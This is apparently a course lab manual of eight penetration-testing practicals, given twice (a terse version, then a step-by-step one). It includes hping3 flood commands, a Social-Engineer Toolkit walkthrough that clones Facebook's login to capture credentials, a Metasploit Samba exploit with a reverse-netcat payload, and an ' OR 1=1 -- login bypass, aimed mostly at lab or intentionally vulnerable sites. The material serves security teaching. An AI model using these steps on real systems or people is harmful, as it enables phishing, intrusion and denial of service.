Practical 1: Kali Linux Lab Setup
Where: VirtualBox (host) → then Kali VM terminal
    1. Install VirtualBox → download Kali ISO.
    2. VirtualBox → New → Name: Kali Linux, Type: Linux, Version: Debian (64-bit).
    3. RAM: 2GB min (4GB recommended). Disk: 30GB min.
    4. Settings → Storage → attach Kali ISO → Start VM → install Kali → restart.
    5. In Kali terminal, update system:
sudo apt update && sudo apt upgrade -y
    6. Install extra tools:
sudo apt-get install net-tools
sudo apt-get install openvas
    7. Enable SSH:
sudo systemctl enable ssh
sudo systemctl start ssh
    8. Network config: Settings → Network → Adapter 1 → choose Host-only Adapter (isolated) or NAT Network (internet access).
    9. Test the lab:
nmap -sV [target_ip]

Practical 2: OSINT & Passive Recon
Where: Windows Command Prompt
ping www.certifiedhacker.com
ping www.certifiedhacker.com -f -l 1500
ping www.certifiedhacker.com -f -l 1300
ping www.certifiedhacker.com -f -l 1473
ping www.certifiedhacker.com -f -l 1472
ping www.certifiedhacker.com -i 3
tracert www.certifiedhacker.com
ping www.certifiedhacker.com -i 2 -n 1
ping www.certifiedhacker.com -i 3 -n 1
ping www.certifiedhacker.com -i 4 -n 1
ping www.certifiedhacker.com -i 15 -n 1
ping www.certifiedhacker.com -i 20 -n 1
ping www.certifiedhacker.com -i 24 -n 1
DNS lookup (type nslookup to enter interactive mode):
nslookup
set type=a
www.certifiedhacker.com
set type=cname
certifiedhacker.com
set type=a
ns1.bluehost.com
Hping3: -
Go to Kali > Go on terminal
Command: hping3 -c 3 192.168.21.129
hping3 --scan 1-3000 -S 192.168.21.129
hping3 192.168.21.129 --udp --rand-source --data 500
Kali menu > Go To Wireshark > select the network ( eth0)
Command : hping3 192.168.21.129 --udp --rand-source --data 500
Command : hping3 -S 192.168.21.129 -p 80 -c 5
Command : hping3 192.168.21.129 --flood

Practical 3: Host/Port/Service Scanning
Where: Kali → open Zenmap (GUI app from menu)
    1. Enter Target IP in the box (e.g., 192.168.2.162).
    2. Pick Profile (e.g., Intense Scan) → click Scan.
    3. For OS detection, command box:
nmap -O 192.168.2.162
    4. Check results in Nmap Output / Ports-Hosts tabs.

Practical 4: Vulnerability Scanning
A. Nmap (Kali terminal)
ls -al /usr/share/nmap/scripts/ | grep -e 'vulners'
sudo nmap -sV -p21-8080 --script vulners 192.168.15.1
B. Nikto (Kali menu → Vulnerability Analysis → Nikto, or just open terminal)
nikto -h scanner.nmap.org
nikto -h https://nmap.org -ssl
nikto -h 172.16.6.117
cat > domain.txt
scanme.nmap.org
nmap.org
(press Ctrl+D after typing domains to save file)
nikto -h domain.txt
nikto -h nmap.org -o scan.txt

Practical 5: Social Engineering Toolkit (SET)
Where: Kali menu → Exploitation Tools → setoolkit
set> 1          (Social-Engineering Attacks)
set> 2          (Website Attack Vectors)
set:webattack> 3    (Credential Harvester Attack Method)
set:webattack> 2    (Site Cloner)
Enter IP for POST back when asked:
192.168.15.128
Enter URL to clone when asked:
http://www.facebook.com
Open that IP (192.168.15.128) in victim browser → enter any login → check terminal for "WE GOT A HIT!" with captured credentials.

Practical 6: Exploiting Web Apps (OWASP ZAP)
Where: Kali terminal + ZAP GUI
apt install zaproxy
zaproxy
If prompted for Java version:
update-alternatives --config java
(select option number shown, e.g. 2)
Open Firefox (inside Kali) → visit:
certifiedhacker.com
In ZAP GUI:
    1. Click + tab → Spider (or Tools → Spider).
    2. Confirm Starting Point URL → click Start Scan.
    3. Check Alerts tab for vulnerabilities.
    4. Report menu → Generate Report → set title, save path → click Generate Report.

Practical 7: Metasploit Framework
Where: Kali terminal
msfconsole
use auxiliary/scanner/smb/smb_version
show options
set RHOSTS 172.16.6.117
run
Open a second terminal:
searchsploit samba | grep 3.0.20
Back in msfconsole:
grep samba search username map script
use 1
show options

Practical 8: SQL Injection
A. DVWA setup (Kali terminal)
sudo git clone https://github.com/digininja/DVWA.git dvwamsc
mv dvwamsc /var/www/html/
cd /var/www/html/
chmod -R 777 dvwamsc
cd dvwamsc/config
cp config.inc.php.dist config.inc.php
service apache2 start
cd /etc/php/8.4/apache2
mousepad php.ini
In php.ini set:
allow_url_fopen = On
allow_url_include = On
Setup database:
systemctl start mysql
mysql -u root -p
Inside MySQL prompt:
create database dvwa;
create user 'admin'@'127.0.0.1' identified by 'password';
grant all privileges on dvwa.* to 'admin'@'127.0.0.1';
exit
Edit config.inc.php → set db_server, db_database, db_user, db_password to match above.
Then open browser → localhost/dvwamsc → login and test SQLi module.
B. testfire.net (browser only)
    1. Go to testfire.net → Online Banking Login.
    2. In Username field enter:
' OR 1=1 --
    3. Enter any password → click Login → you get admin dashboard access (SQLi bypass confirmed).



__________________________________________________________________________________________________________
__________________________________________________________________________________________________________
___________________________________________________________________________________________________________
__________________________________________________________________________________________________________

Practical 1: Building a Penetration Testing Lab (Kali Linux Setup)
Environment: Your physical computer (Host) → VirtualBox → Kali Linux VM
Step 1: Install VirtualBox
    1. Go to the official VirtualBox website and download the installer for your OS (Windows/Mac/Linux).
    2. Run the installer, click Next through all prompts, finish installation.
    3. Launch VirtualBox once installed.
Step 2: Download Kali Linux ISO
    1. Go to Kali's official website → download the Kali Linux ISO image (choose Installer or VM image).
Step 3: Create the Kali Virtual Machine
    1. Open VirtualBox → click New.
    2. Name: Kali Linux → Type: Linux → Version: Debian (64-bit).
    3. RAM: allocate at least 2GB (4GB recommended).
    4. Choose Create a virtual hard disk now → allocate at least 30GB.
    5. Click Create to finish.
Step 4: Attach ISO and Install
    1. Select your new Kali VM → click Settings → Storage.
    2. Under Controller, click "Empty" → click the small disk icon → Choose a disk file → select the Kali ISO you downloaded.
    3. Click OK → Start the VM.
    4. Follow the on-screen Kali installer (choose language, disk partitioning defaults, set root/user password).
    5. After installation completes, restart the VM — you now have a working Kali desktop.
Step 5: Update Kali (inside Kali terminal)
sudo apt update && sudo apt upgrade -y
Step 6: Install Additional Tools
sudo apt-get install net-tools
sudo apt-get install openvas
Step 7: Enable SSH (for remote lab access)
sudo systemctl enable ssh
sudo systemctl start ssh
Step 8: Configure Network Isolation
    1. In VirtualBox, select your Kali VM → Settings → Network → Adapter 1.
    2. Choose one: 
        ◦ Host-only Adapter → isolates VM from internet, lets VMs talk to each other only.
        ◦ NAT Network → lets VM access internet but stays separate from your main home/office network.
Step 9: Test the Lab
Set up a second VM as a "target" (any OS), then from Kali terminal run:
nmap -sV [target_ip]
If you see open ports and service names in the output, your lab is working correctly.

Practical 2: OSINT & Passive Reconnaissance
Environment: Windows (Command Prompt) — not Kali.
Step 1: Open Command Prompt
Press Win key → type cmd → right-click → Run as Administrator.
Step 2: Basic Ping
ping www.certifiedhacker.com
Expected output: Replies with bytes=32, time in ms, TTL value, and 0% packet loss.
Step 3: Fragmentation Test (large packet, Don't Fragment flag)
ping www.certifiedhacker.com -f -l 1500
Expected output: "Packet needs to be fragmented but DF set" → 100% loss (packet too big for the path MTU).
Step 4: Narrow Down the MTU (Maximum Transmission Unit)
Run each of these one at a time to find the exact cutoff:
ping www.certifiedhacker.com -f -l 1300
ping www.certifiedhacker.com -f -l 1473
ping www.certifiedhacker.com -f -l 1472
    • -l 1300 → succeeds (0% loss)
    • -l 1473 → fails (needs fragmentation)
    • -l 1472 → succeeds — this confirms 1472 bytes is the max payload before the 28-byte IP+ICMP header pushes it over the 1500-byte MTU limit.
Step 5: TTL (Time To Live) Test
ping www.certifiedhacker.com -i 3
Expected output: "TTL expired in transit" replies from an intermediate router — this shows the packet died at hop 3 (since TTL was set too low to reach the destination).
Step 6: Full Route Trace
tracert www.certifiedhacker.com
Expected output: A numbered list of all routers (hops) between you and the destination server, ending at the target.
Step 7: Manual Hop-by-Hop Tracing
Run these one at a time (increasing TTL, sending only 1 packet each):
ping www.certifiedhacker.com -i 2 -n 1
ping www.certifiedhacker.com -i 3 -n 1
ping www.certifiedhacker.com -i 4 -n 1
ping www.certifiedhacker.com -i 15 -n 1
ping www.certifiedhacker.com -i 20 -n 1
ping www.certifiedhacker.com -i 24 -n 1
At each TTL value, you'll see a different router reply with "TTL expired in transit," until TTL=24 shows the final destination server's real reply — manually confirming the same path tracert finds automatically.
Step 8: DNS Lookup (nslookup)
Type to enter interactive mode:
nslookup
Your prompt changes to >. Now type these one line at a time:
set type=a
www.certifiedhacker.com
Output: Shows the resolved IP address (A record), e.g., 162.241.216.11.
set type=cname
certifiedhacker.com
Output: Shows the domain's primary nameserver (e.g., ns1.bluehost.com), mail admin, refresh/retry/expire values.
set type=a
ns1.bluehost.com
Output: Resolves the nameserver's own IP address.
Type exit to leave nslookup.

Practical 3: Host, Port & Service Scanning
Environment: Kali Linux — using Zenmap (a GUI frontend for Nmap, pre-installed in Kali).
Step 1: Open Zenmap
    1. Click the Kali menu icon (top-left corner, the dragon/Kali symbol).
    2. Type zenmap in the search bar → click to open it.
Step 2: Run a Basic Scan
    1. In the Target field, type the IP address of your target machine, e.g.: 
    2. 192.168.2.162
    3. In the Profile dropdown, select Intense Scan (as done in the PDF).
    4. Click Scan.
Step 3: OS Detection Scan (manual command)
You can also directly type into the Command field:
nmap -O 192.168.2.162
Click Scan.
Step 4: Read the Output
In the Nmap Output tab you will see something like:
Host is up
PORT      STATE   SERVICE
80/tcp    open    http
135/tcp   open    msrpc
139/tcp   open    netbios-ssn
445/tcp   open    microsoft-ds
1433/tcp  open    ms-sql-s
3306/tcp  open    mysql
3389/tcp  open    ms-wbt-server
Below this, Nmap also prints an OS fingerprint guess (may say "No exact OS matches" if uncertain).
Step 5: Explore Other Tabs
Click through Ports/Hosts, Topology, Host Details, Scans tabs on the right to see the same data organized differently (useful for reporting).

Practical 4: Vulnerability Scanning
Environment: Kali Linux terminal.
Part A: Using Nmap's vulners script
Step 1: Confirm the script is installed
ls -al /usr/share/nmap/scripts/ | grep -e 'vulners'
Expected output: A line showing vulners.nse file exists.
Step 2: Run the vulnerability scan
sudo nmap -sV -p21-8080 --script vulners 192.168.15.1
    • -sV = detect service versions
    • -p21-8080 = scan ports 21 through 8080
    • --script vulners = cross-check detected versions against known CVE database
Expected output: List of open ports with service name + version (e.g., "Microsoft SQL Server 2008 R2," "Microsoft Windows RPC"), and any matching CVEs if the vulners database has entries for that version.
Part B: Using Nikto (Web Vulnerability Scanner)
Step 1: Open Nikto
Click Kali menu → 02 - Vulnerability Analysis → Nikto.
(This opens a terminal pre-loaded to run Nikto commands.)
Step 2: Basic scan by hostname
nikto -h scanner.nmap.org
Expected output: Server type (e.g., Apache/2.4.6 CentOS), list of missing security headers (X-Frame-Options, X-Content-Type-Options), and any redirect notices.
Step 3: Scan over HTTPS/SSL
nikto -h https://nmap.org -ssl
Expected output: Same header checks plus SSL certificate details (issuer, subject, cipher used).
Step 4: Scan by raw IP address
nikto -h 172.16.6.117
Expected output: Server banner (e.g., Microsoft-HTTPAPI/2.0), total requests sent, and number of findings reported.
Step 5: Scan multiple targets using a list file
Create the file (type each domain on its own line, then press Ctrl+D to save and exit):
cat > domain.txt
scanme.nmap.org
nmap.org
Then scan using the file as input:
nikto -h domain.txt
Step 6: Save scan results to a file
nikto -h nmap.org -o scan.txt
This performs the same scan but also saves the output into scan.txt in your current directory (check with cat scan.txt or ls).

Practical 5: Social Engineering Toolkit (SET)
Environment: Kali Linux terminal + any browser (attacker and "victim" can be same or different machines on same network).
Step 1: Open SET
Click Kali menu icon → 08 - Exploitation Tools → setoolkit.
Step 2: Navigate the Menu
Terminal shows a numbered menu — type the number and press Enter at each step:
1
(Selects: Social-Engineering Attacks)
2
(Selects: Website Attack Vectors)
3
(Selects: Credential Harvester Attack Method)
2
(Selects: Site Cloner)
Step 3: Enter IP for Credential Capture
When prompted Enter the IP address for POST back in Harvester/Tabnabbing: type your Kali machine's own IP (find it with ifconfig or ip a in another terminal first), for example:
192.168.15.128
Step 4: Enter the Site to Clone
When prompted Enter the url to clone: type:
http://www.facebook.com
Expected output:
[*] Cloning the website: https://login.facebook.com/login.php
[*] The Social-Engineer Toolkit Credential Harvester Attack
[*] Credential Harvester is running on port 80
Step 5: Test the Fake Page
    1. On any browser (victim machine or same machine), open: 
    2. http://192.168.15.128
    3. You'll see a page that looks exactly like Facebook's login.
    4. Type any username and password → click Login/submit.
Step 6: Check Captured Credentials
Back in the SET terminal, you will see:
[*] WE GOT A HIT! Printing the output:
POSSIBLE USERNAME FIELD FOUND: ...
followed by the exact username/password you typed in — confirming the phishing capture worked.

Practical 6: Exploiting Web Applications (OWASP ZAP)
Environment: Kali terminal + ZAP GUI + Firefox (inside Kali).
Step 1: Install ZAP
apt install zaproxy
Step 2: Launch ZAP
zaproxy
Expected output: Found Java version 23-ea, ZAP 2.15.0 started.
Step 3: Fix Java Version (if prompted/needed)
update-alternatives --config java
You'll see a numbered list of installed Java versions — type the number matching the version ZAP needs (in the PDF, option 2) and press Enter.
Step 4: Open the Target Site in Firefox
    1. Open Firefox (inside Kali).
    2. Visit: 
    3. certifiedhacker.com
(ZAP automatically captures this traffic since it's acting as a proxy.)
Step 5: Confirm Site Appears in ZAP
Go back to the ZAP window → check the Sites panel on the left — you should see http://www.certifiedhacker.com listed.
Step 6: Run the Spider (crawls entire site)
    1. Click the "+" tab next to existing tabs → select Spider (or go to Tools → Spider).
    2. In the Spider window, confirm Starting Point shows the correct URL.
    3. Click Start Scan.
Step 7: Check Alerts
Click the Alerts tab (bottom panel) → review the vulnerabilities ZAP flagged, e.g.:
    • Missing security headers
    • Informational disclosures
Step 8: Generate a Report
    1. Click Report menu → Generate Report.
    2. Set: 
        ◦ Report Title: ZAP Scanning Report
        ◦ Report Directory: e.g., /root/Desktop
    3. Click Generate Report.
    4. Expected output: An HTML report opens automatically in Firefox showing summaries and alert counts by risk level.

Practical 7: Metasploit Framework
Environment: Kali Linux terminal (two terminals needed).
Step 1: Launch Metasploit
msfconsole
Expected output: ASCII banner loads, prompt becomes msf6 >.
Step 2: Load the SMB Version Scanner Module
use auxiliary/scanner/smb/smb_version
show options
Expected output: Lists required fields: RHOSTS, RPORT, THREADS.
Step 3: Set Target IP
set RHOSTS 172.16.6.117
Step 4: Run the Scan
run
Expected output:
[*] 172.16.6.117:445 - SMB Detected (versions:2, 3)...
[*] Scanned 1 of 1 hosts (100% complete)
This reveals the SMB version and domain info of the target.
Step 5: Search for Known Exploits (in a second terminal)
Open a new terminal window (don't close msfconsole) and run:
searchsploit samba | grep 3.0.20
Expected output: Lists matching exploit scripts for that Samba version (e.g., "Username map script" exploit).
Step 6: Search Within Metasploit Console
Go back to the msfconsole terminal (still running) and type:
grep samba search username map script
Expected output:
1  exploit/multi/samba/usermap_script  ...  excellent  ...
Step 7: Load and Inspect the Exploit Module
use 1
show options
Expected output: Shows options including RHOSTS, RPORT (139), CHOST, and payload settings (cmd/unix/reverse_netcat).
Step 8: Set Target and Run (to complete exploitation)
set RHOSTS [target_ip]
exploit

Practical 8: SQL Injection
Part A: Using DVWA (Damn Vulnerable Web Application)
Environment: Kali Linux terminal.
Step 1: Clone DVWA from GitHub
sudo git clone https://github.com/digininja/DVWA.git dvwamsc
Step 2: Move It to the Web Server Directory
mv dvwamsc /var/www/html/
cd /var/www/html/
chmod -R 777 dvwamsc
Step 3: Set Up the Config File
cd dvwamsc/config
cp config.inc.php.dist config.inc.php
Step 4: Start Apache Web Server
service apache2 start
Step 5: Edit PHP Settings
cd /etc/php/8.4/apache2
mousepad php.ini
Inside the editor, find and set these lines:
allow_url_fopen = On
allow_url_include = On
Save and close the editor.
Step 6: Set Up the Database
systemctl start mysql
mysql -u root -p
Enter your MySQL root password when prompted. Then, inside the MySQL prompt, run:
create database dvwa;
create user 'admin'@'127.0.0.1' identified by 'password';
grant all privileges on dvwa.* to 'admin'@'127.0.0.1';
exit
Step 7: Configure Database Connection in DVWA
Open and edit config.inc.php (in /var/www/html/dvwamsc/config/) and make sure these match what you just created:
$_DVWA['db_server']   = '127.0.0.1';
$_DVWA['db_database'] = 'dvwa';
$_DVWA['db_user']     = 'admin';
$_DVWA['db_password'] = 'password';
$_DVWA['db_port']     = '3306';
Step 8: Access DVWA and Test SQL Injection
    1. Open Firefox inside Kali → go to: 
    2. localhost/dvwamsc
    3. Click Create/Reset Database (first-time setup) if prompted.
    4. Login with default DVWA credentials (admin/password, unless you changed them).
    5. Navigate to the SQL Injection module in the DVWA menu and test various payloads there.
Part B: Using testfire.net (quick login bypass demo)
Environment: Any browser (Firefox/Chrome) — no Kali required for this part.
Step 1: Navigate to the Site
Open browser → search:
testfire.net
Click on the result → Online Banking Login.
Step 2: Try Normal Login (fails)
Enter any random username/password → click Login.
Expected output: "Login Failed: We're sorry, but this username or password was not found in our system."
Step 3: Perform the SQL Injection
In the Username field, type exactly:
' OR 1=1 --
In the Password field, type anything (e.g., test).
Click Login.
Step 4: Confirm the Bypass
Expected output: You are logged in as "Hello Admin User" with full account access — confirming the login form is vulnerable to classic SQL injection authentication bypass (the injected OR 1=1 always evaluates true, and -- comments out the rest of the SQL query).
